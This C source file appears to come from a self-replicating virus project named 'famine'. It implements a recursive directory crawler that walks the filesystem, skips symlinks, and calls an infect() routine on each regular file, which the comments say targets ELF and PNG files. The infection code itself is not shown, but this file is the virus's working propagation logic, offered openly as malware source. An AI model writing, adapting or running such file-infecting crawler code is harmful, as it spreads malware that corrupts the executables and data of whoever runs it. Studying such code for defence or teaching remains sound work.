
#include "includes/famine.h"
#include <dirent.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <sys/stat.h>
#include <stdlib.h>

static char *createNextLocation(const char *current_location, const char *to_go)
{
	char	*new_location = NULL;
	// Calculate the total size of our new string
	size_t	new_location_size = fn_strlen(current_location) + fn_strlen(to_go) + 1 + 1;

	if (!current_location || !to_go)
		return (NULL);
	// Allocate memory for the new string
	new_location = malloc(new_location_size * sizeof(char));
	if (!new_location)
		return (new_location);

	// 1 for the "/" between the current_location adn the to_go
	// 1 for the "\0" at the end
	snprintf(new_location, new_location_size, "%s/%s" , current_location, to_go);
	return (new_location);
}

/*
 * @name   getEntryType
 * @brief  Get the type of the entry
 * @return It return a t_entry_type with the corresponding type
 */
static t_entry_type	getEntryType(const char *filepath)
{
	struct stat st;

	if (lstat(filepath, &st) == -1)
		return (ENTRY_ERROR);
	if (S_ISLNK(st.st_mode))
		return (ENTRY_INVALID);
	if (S_ISREG(st.st_mode))
		return (ENTRY_REGULAR);
	if (S_ISDIR(st.st_mode))
		return (ENTRY_DIR);
	return (ENTRY_INVALID);
}

/*
 * @name   crawl
 * @brief  This function will search in every sub-directory recursively to find
 *         if there an ELF (both 32/64 bits there)
 * @return true if the function have it norrmal behiavor, false if a probleme happend
 */
t_crawling_status	crawl(char *current_location, size_t iteration)
{
	// "de" is the structure who represente the current entry on the directory.
	// It provided information like his name, his mode (if is file, directory,
	// symlink, ...) and many more information
	struct dirent		*de;
	// "dir_ptr" is simply a pointer to the current directory
	DIR					*dir_ptr;
	// "new_location" is a string who will contain the new location path on the
	// system. He is craft with the location we are currently on and the entry
	// we currently have
	char				*new_location = NULL;
	// "cr" is an enum with error code to keep a trace in case of failure on the crawler part
	t_crawling_status	cr = CRAWLER_CONTINUE;

	if (iteration == MAX_RECURSION)
		return (CRAWLER_STOP);

	// Open the current directory
	dir_ptr = opendir(current_location);
	if (!dir_ptr)
	{
		fprintf(stderr, "Error: Failed to open the directory %s\n", current_location);
		return (CRAWLER_ERROR);
	}

	while ((de = readdir(dir_ptr)))
	{
		// Ignore directory . and ..
		if (fn_strcmp(de->d_name, ".") == 0 || fn_strcmp(de->d_name, "..") == 0)
			continue;
		// Create the string with the new location on it /!\ memory allocation here
		new_location = createNextLocation(current_location, de->d_name);
		if (!new_location)
		{
			fprintf(stderr, "Error: Failed to allocated memory for %s/%s\n", current_location, de->d_name);
			goto epilogue;
		}

		t_entry_type	type = getEntryType(new_location);
		if (type == ENTRY_DIR)
		{
			// If the current entry is a directory, our program will be recursivelly called
			// the function himself to go on the directory and sesarch for file on it
			cr = crawl(new_location, iteration + 1);
			if (cr == CRAWLER_ERROR)
				goto epilogue;
		}
		else if (type == ENTRY_REGULAR)
		{
			// If the entry is a regular file, our program will try to infect it if is
			// and ELF or PNG file
			printf("Infecting %s\n", new_location);
			infect(new_location);
		}
		if (new_location)
		{
			// Since new_location is allocated, we need to free it
			free(new_location);
			new_location = NULL;
		}
	}
	epilogue:
		closedir(dir_ptr);
		if (new_location)
		{
			free(new_location);
			new_location = NULL;
		}
	return (cr);
}
